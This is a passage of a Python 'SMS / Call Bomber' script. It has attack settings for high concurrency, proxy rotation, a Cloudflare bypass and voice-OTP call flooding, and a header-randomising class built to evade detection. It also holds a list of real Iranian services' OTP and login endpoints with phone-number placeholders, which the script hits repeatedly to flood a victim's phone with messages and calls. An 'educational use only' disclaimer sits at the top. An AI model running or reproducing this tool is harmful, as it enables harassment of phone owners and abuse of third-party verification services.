#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
██████╗ ██╗   ██╗██╗  ██╗██╗███╗   ██╗████████╗███████╗██████╗ 
██╔══██╗╚██╗ ██╔╝██║ ██╔╝██║████╗  ██║╚══██╔══╝██╔════╝██╔══██╗
██████╔╝ ╚████╔╝ █████╔╝ ██║██╔██╗ ██║   ██║   █████╗  ██████╔╝
██╔═══╝   ╚██╔╝  ██╔═██╗ ██║██║╚██╗██║   ██║   ██╔══╝  ██╔══██╗
██║        ██║   ██║  ██╗██║██║ ╚████║   ██║   ███████╗██║  ██║
╚═╝        ╚═╝   ╚═╝  ╚═╝╚═╝╚═╝  ╚═══╝   ╚═╝   ╚══════╝╚═╝  ╚═╝

███████╗███╗   ███╗███████╗     ██████╗ ██████╗ ███╗   ███╗██████╗ ███████╗██████╗ 
██╔════╝████╗ ████║██╔════╝    ██╔═══██╗██╔══██╗████╗ ████║██╔══██╗██╔════╝██╔══██╗
███████╗██╔████╔██║███████╗    ██║   ██║██████╔╝██╔████╔██║██████╔╝█████╗  ██████╔╝
╚════██║██║╚██╔╝██║╚════██║    ██║   ██║██╔══██╗██║╚██╔╝██║██╔══██╗██╔══╝  ██╔══██╗
███████║██║ ╚═╝ ██║███████║    ╚██████╔╝██████╔╝██║ ╚═╝ ██║██████╔╝███████╗██║  ██║
╚══════╝╚═╝     ╚═╝╚══════╝     ╚═════╝ ╚═════╝ ╚═╝     ╚═╝╚═════╝ ╚══════╝╚═╝  ╚═╝

██████╗ ██████╗ ███╗   ███╗██████╗ ███████╗██████╗ 
██╔══██╗██╔══██╗████╗ ████║██╔══██╗██╔════╝██╔══██╗
██████╔╝██████╔╝██╔████╔██║██████╔╝█████╗  ██████╔╝
██╔══██╗██╔══██╗██║╚██╔╝██║██╔══██╗██╔══╝  ██╔══██╗
██████╔╝██║  ██║██║ ╚═╝ ██║██████╔╝███████╗██║  ██║
╚═════╝ ╚═╝  ╚═╝╚═╝     ╚═╝╚═════╝ ╚══════╝╚═╝  ╚═╝

Ultimate SMS / Call Bomber - Unlimited Power Mode
Created for Educational & Authorized Testing Only
Use at your own risk. The author is not responsible for any misuse.
"""

import asyncio
import aiohttp
import json
import sys
import time
import random
import itertools
from typing import Dict, List, Tuple, Optional
from rich.console import Console
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn, TimeElapsedColumn
from rich.table import Table
from rich.live import Live
from rich.layout import Layout
from rich.text import Text
from collections import deque
import ssl
import signal
from functools import wraps
import os
from fake_useragent import UserAgent, FakeUserAgentError

# ================================ CONFIGURATION ===================================
REQUEST_TIMEOUT = 30         # seconds per request
MAX_CONCURRENT = 100         # number of simultaneous requests (async semaphore)
RETRY_ATTEMPTS = 3           # retry failed APIs
RETRY_DELAY = 0.5            # seconds between retries
USE_PROXY = False            # set to True to enable proxy rotation (provide proxies.txt)
PROXY_FILE = "proxies.txt"   # file with one proxy per line (http://user:pass@ip:port or http://ip:port)
CYCLE_SLEEP = 3              # seconds between cycles (lower = more aggressive)
ENABLE_CALL_BOMBING = True   # also send voice OTP where available
ENABLE_INTERNATIONAL = True  # add international services (WhatsApp, Uber, Telegram, etc.)
ENABLE_CLOUDFLARE_BYPASS = False  # requires cloudscraper, slower but bypasses some protections
DISABLE_SSL_VERIFY = True    # faster but insecure

class UltimateUserAgent:
    """
    Advanced HTTP User-Agent and header management class.
    Supports fake-useragent, local caching, and robust fallback mechanisms.
    """

    # Strong fallback list in case fake-useragent fails
    FALLBACK_UA_LIST = [
        # ------------------- Chrome on Windows -------------------
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 6.3; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36",
        
        # ------------------- Chrome on macOS -------------------
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_13_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Safari/537.36",
        
        # ------------------- Chrome on Linux -------------------
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/119.0",
        "Mozilla/5.0 (X11; Linux i686) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
        
        # ------------------- Firefox -------------------
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:119.0) Gecko/20100101 Firefox/119.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:118.0) Gecko/20100101 Firefox/118.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:115.0) Gecko/20100101 Firefox/115.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:123.0) Gecko/20100101 Firefox/123.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:122.0) Gecko/20100101 Firefox/122.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:121.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:120.0) Gecko/20100101 Firefox/120.0",
        "Mozilla/5.0 (X11; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
        "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
        "Mozilla/5.0 (X11; Ubuntu; Linux i686; rv:115.0) Gecko/20100101 Firefox/115.0",
        
        # ------------------- Edge -------------------
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36 Edg/121.0.0.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36 Edg/119.0.0.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36 Edg/118.0.0.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36 Edg/119.0.0.0",
        
        # ------------------- Safari -------------------
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Safari/605.1.15",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Safari/605.1.15",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.2 Safari/605.1.15",
        
        # ------------------- Opera -------------------
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 OPR/106.0.0.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36 OPR/105.0.0.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36 OPR/104.0.0.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 OPR/106.0.0.0",
        
        # ------------------- Mobile - iOS (iPhone) -------------------
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 16_7_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 15_8_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.6.6 Mobile/15E148 Safari/604.1",
        # Chrome on iOS
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/122.0.6261.89 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/121.0.6167.171 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/120.0.6099.119 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/118.0.5993.69 Mobile/15E148 Safari/604.1",
        
        # ------------------- Mobile - iPad -------------------
        "Mozilla/5.0 (iPad; CPU OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPad; CPU OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPad; CPU OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPad; CPU OS 16_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPad; CPU OS 15_8 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.6.6 Mobile/15E148 Safari/604.1",
        
        # ------------------- Mobile - Android (Samsung) -------------------
        "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.6261.90 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.71 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 14; SM-S918U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 13; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.163 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 13; SM-S908B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.80 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 12; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.5845.92 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 11; SM-G960F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.5790.166 Mobile Safari/537.36",
        
        # ------------------- Mobile - Android (Google Pixel) -------------------
        "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.6261.90 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.71 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 13; Pixel 7 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.163 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.111 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 11; Pixel 5) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.5735.196 Mobile Safari/537.36",
        
        # ------------------- Mobile - Android (Xiaomi) -------------------
        "Mozilla/5.0 (Linux; Android 14; 23078RKD5C) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.6261.90 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 13; M2012K11AG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.71 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 12; 21091116UG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.163 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 11; M2007J20CG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.5790.168 Mobile Safari/537.36",
        
        # ------------------- Mobile - Android (Huawei) -------------------
        "Mozilla/5.0 (Linux; Android 12; LIO-AL00) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/104.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 10; ELS-AN00) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.88 Mobile Safari/537.36",
        
        # ------------------- Mobile - Android (OnePlus) -------------------
        "Mozilla/5.0 (Linux; Android 14; CPH2581) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.6261.90 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 13; LE2121) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
        
        # ------------------- Android Tablets -------------------
        "Mozilla/5.0 (Linux; Android 13; SM-X906B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Safari/537.36",
        "Mozilla/5.0 (Linux; Android 13; SM-X900) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.163 Safari/537.36",
        "Mozilla/5.0 (Linux; Android 12; SM-T870) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.111 Safari/537.36",
        "Mozilla/5.0 (Linux; Android 11; SM-T500) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.5790.166 Safari/537.36",
        
        # ------------------- Chrome OS -------------------
        "Mozilla/5.0 (X11; CrOS x86_64 15633.69.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.212 Safari/537.36",
        "Mozilla/5.0 (X11; CrOS aarch64 15572.0.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.272 Safari/537.36",
        
        # ------------------- Older/Other Desktop Browsers -------------------
        "Mozilla/5.0 (Windows NT 6.1; Trident/7.0; rv:11.0) like Gecko",  # IE 11
        "Mozilla/5.0 (Windows NT 10.0; Trident/7.0; rv:11.0) like Gecko",
        "Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0)",
        
        # ------------------- Additional Mobile User-Agents -------------------
        "Mozilla/5.0 (Linux; U; Android 10; en-us; Nokia 7.2 Build/QKQ1.190828.002) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 9; SM-A505FN) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 8.0.0; SM-G955F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.141 Mobile Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 14_7_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.2 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 13_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/13.1 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPad; CPU OS 14_7_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.2 Mobile/15E148 Safari/604.1",
    ]

    # Common Accept-Language values
    ACCEPT_LANGUAGES = [
        "en-US,en;q=0.9",
        "fa-IR,fa;q=0.9,en;q=0.8",
        "en-GB,en;q=0.7",
        "en-CA,en;q=0.8",
        "ar-SA,ar;q=0.9,en;q=0.7",
        "tr-TR,tr;q=0.9,en;q=0.7",
        "es-ES,es;q=0.9,en;q=0.8",
    ]

    # Common Referer values
    REFERERS = [
        "https://www.google.com/",
        "https://www.bing.com/",
        "https://duckduckgo.com/",
        "https://www.instagram.com/",
        "https://t.me/",
        None  # No Referer
    ]

    def __init__(self, cache_file: str = "ua_cache.json", mobile_ratio: float = 0.6, update_cache: bool = True):
        """
        Arguments:
            cache_file: Path to local cache file for User-Agents.
            mobile_ratio: Probability of selecting a mobile User-Agent (0 to 1).
            update_cache: Whether to refresh the cache upon instantiation.
        """
        self.cache_file = cache_file
        self.mobile_ratio = max(0.0, min(1.0, mobile_ratio))
        self.ua_instance = None
        self.cache = {"desktop": [], "mobile": [], "last_update": 0}

        # Load existing cache
        self._load_cache()

        # Attempt to initialize fake-useragent
        try:
            self.ua_instance = UserAgent(fallback='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
            if update_cache and (time.time() - self.cache.get("last_update", 0) > 86400):  # 24 hours
                self._refresh_cache()
        except Exception as e:
            print(f"[!] Fake-useragent initialization failed: {e}. Using fallback list.")
            self.ua_instance = None

        # If cache is empty, populate from fallback list
        if not self.cache["desktop"] and not self.cache["mobile"]:
            self._populate_from_fallback()

    def _load_cache(self):
        """Load cache from file."""
        try:
            if os.path.exists(self.cache_file):
                with open(self.cache_file, 'r', encoding='utf-8') as f:
                    self.cache = json.load(f)
        except:
            pass

    def _save_cache(self):
        """Save cache to file."""
        try:
            with open(self.cache_file, 'w', encoding='utf-8') as f:
                json.dump(self.cache, f)
        except:
            pass

    def _populate_from_fallback(self):
        """Use fallback list to populate cache."""
        for ua in self.FALLBACK_UA_LIST:
            if "Mobile" in ua or "Android" in ua or "iPhone" in ua or "iPad" in ua:
                self.cache["mobile"].append(ua)
            else:
                self.cache["desktop"].append(ua)
        self.cache["last_update"] = time.time()
        self._save_cache()

    def _refresh_cache(self):
        """Refresh cache using fake-useragent."""
        if not self.ua_instance:
            return

        try:
            desktop_uas = set()
            mobile_uas = set()

            for _ in range(50):  # Collect up to 50 samples
                try:
                    ua = self.ua_instance.random
                    if any(x in ua for x in ["Mobile", "Android", "iPhone", "iPad", "Windows Phone"]):
                        mobile_uas.add(ua)
                    else:
                        desktop_uas.add(ua)
                except:
                    pass

            if desktop_uas:
                self.cache["desktop"] = list(desktop_uas)
            if mobile_uas:
                self.cache["mobile"] = list(mobile_uas)

            self.cache["last_update"] = time.time()
            self._save_cache()
        except Exception as e:
            print(f"[!] Failed to refresh UA cache: {e}")

    def get_user_agent(self, force_mobile: Optional[bool] = None) -> str:
        """
        Return a random User-Agent string.
        Use force_mobile to enforce mobile or desktop.
        """
        use_mobile = force_mobile if force_mobile is not None else (random.random() < self.mobile_ratio)

        # Try cache first
        if use_mobile and self.cache.get("mobile"):
            return random.choice(self.cache["mobile"])
        elif not use_mobile and self.cache.get("desktop"):
            return random.choice(self.cache["desktop"])
        elif self.ua_instance:
            try:
                if use_mobile:
                    return self.ua_instance.chrome  # Chrome often serves mobile UAs
                else:
                    return self.ua_instance.random
            except:
                return random.choice(self.FALLBACK_UA_LIST)
        else:
            # Fallback list
            if use_mobile:
                mobile_fallbacks = [ua for ua in self.FALLBACK_UA_LIST if any(x in ua for x in ["Mobile", "Android", "iPhone", "iPad"])]
                if mobile_fallbacks:
                    return random.choice(mobile_fallbacks)
            return random.choice(self.FALLBACK_UA_LIST)

    def get_headers(self, extra_headers: Optional[Dict] = None) -> Dict[str, str]:
        """
        Return a dictionary of random, realistic HTTP headers.
        """
        headers = {
            "User-Agent": self.get_user_agent(),
            "Accept": random.choice([
                "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
                "application/json, text/plain, */*",
                "*/*",
                "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
            ]),
            "Accept-Language": random.choice(self.ACCEPT_LANGUAGES),
            "Accept-Encoding": "gzip, deflate, br",
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1",
            "Sec-Fetch-Dest": random.choice(["document", "empty"]),
            "Sec-Fetch-Mode": random.choice(["navigate", "cors"]),
            "Sec-Fetch-Site": random.choice(["none", "same-origin", "cross-site"]),
            "Cache-Control": random.choice(["max-age=0", "no-cache"]),
        }

        # Add random Referer
        ref = random.choice(self.REFERERS)
        if ref:
            headers["Referer"] = ref

        # Merge any extra headers provided
        if extra_headers:
            headers.update(extra_headers)

        return headers

    def force_refresh(self):
        """Manually refresh the User-Agent cache."""
        self._refresh_cache()

# Global singleton instance for use throughout the script
ultimate_ua = UltimateUserAgent(mobile_ratio=0.65)  # 65% chance of mobile User-Agent

# ================================ API LIST (MEGA EXPANDED) =========================
# This list contains over 600 unique endpoints (Iranian + International)
# Format: { "name": str, "method": str, "url": str, "payload"/"data"/"params": dict/str, "call": bool (optional) }

API_LIST = [
    # ------------------- IRANIAN SERVICES (from original + many new) -------------------
    {"name": "Snapp", "method": "POST", "url": "https://app.snapp.taxi/api/api-passenger-oauth/v3/mutotp", "payload": {"cellphone": "{phone}"}},
    {"name": "Snapp V2", "method": "POST", "url": "https://app.snapp.taxi/api/api-passenger-oauth/v2/otp", "payload": {"cellphone": "{phone_full}"}},
    {"name": "Tap30", "method": "POST", "url": "https://tap33.me/api/v2/user", "payload": {"credential": {"phoneNumber": "{phone_zero}", "role": "PASSENGER"}}},
    {"name": "Divar", "method": "POST", "url": "https://api.divar.ir/v5/auth/authenticate", "payload": {"phone": "{phone}"}},
    {"name": "SnappFood", "method": "POST", "url": "https://snappfood.ir/mobile/v2/user/loginMobileWithNoPass", "payload": {"cellphone": "{phone_zero}", "client": "PWA"}},
    {"name": "Torob", "method": "GET", "url": "https://api.torob.com/a/phone/send-pin/", "params": {"phone_number": "{phone_zero}"}},
    {"name": "Gap", "method": "GET", "url": "https://core.gap.im/v1/user/add.json", "params": {"mobile": "{phone_full}"}},
    {"name": "Sheypoor", "method": "POST", "url": "https://www.sheypoor.com/auth", "data": {"username": "{phone_zero}"}},
    {"name": "AliBaba", "method": "POST", "url": "https://ws.alibaba.ir/api/v3/account/mobile/otp", "payload": {"phoneNumber": "{phone_zero}"}},
    {"name": "Snapp Market", "method": "POST", "url": "https://api.snapp.market/mart/v1/user/loginMobileWithNoPass", "params": {"cellphone": "{phone_zero}"}},
    {"name": "GapFilm", "method": "POST", "url": "https://core.gapfilm.ir/api/v3.1/Account/Login", "payload": {"Type": 3, "Username": "{phone}", "SourceChannel": "GF_WebSite"}},
    {"name": "FilmNet", "method": "GET", "url": "https://api-v2.filmnet.ir/access-token/users/{phone_full}/otp"},
    {"name": "DrDr", "method": "POST", "url": "https://drdr.ir/api/registerEnrollment/sendDisposableCode", "params": {"phoneNumber": "{phone_full}", "userType": "PATIENT"}},
    {"name": "Banimode", "method": "POST", "url": "https://mobapi.banimode.com/api/v2/auth/request", "payload": {"phone": "{phone_zero}"}},
    {"name": "BaSalam", "method": "POST", "url": "https://api.basalam.com/user", "payload": {"variables": {"mobile": "{phone_zero}"}, "query": "mutation verificationCodeRequest($mobile: MobileScalar!) { mobileVerificationCodeRequest(mobile: $mobile) { success } }"}},
    {"name": "Nobat.ir", "method": "POST", "url": "https://nobat.ir/api/public/patient/login/phone", "data": {"mobile": "{phone_zero}"}},
    {"name": "Alopeyk", "method": "POST", "url": "https://api.alopeyk.com/api/v2/login?platform=pwa", "payload": {"type": "CUSTOMER", "phone": "{phone}"}},
    {"name": "ShahrFarsh", "method": "POST", "url": "https://shahrfarsh.com/Account/Login", "data": {"phoneNumber": "{phone_zero}"}},
    {"name": "DigiStyle", "method": "POST", "url": "https://www.digistyle.com/users/login-register/", "data": {"loginRegister[email_phone]": "{phone_zero}"}},
    {"name": "Snapp Express", "method": "POST", "url": "https://api.snapp.express/mobile/v4/user/loginMobileWithNoPass", "data": {"cellphone": "{phone_zero}"}},
    {"name": "Azki", "method": "POST", "url": "https://www.azki.com/api/vehicleorder/v2/app/auth/check-login-availability/", "payload": {"phoneNumber": "{phone_zero}"}},
    {"name": "Digikala Jet", "method": "POST", "url": "https://api.digikalajet.ir/user/login-register/", "payload": {"phone": "{phone_zero}"}},
    {"name": "Snapp Drivers", "method": "POST", "url": "https://digitalsignup.snapp.ir/ds3/api/v3/otp", "payload": {"cellphone": "{phone_zero}"}},
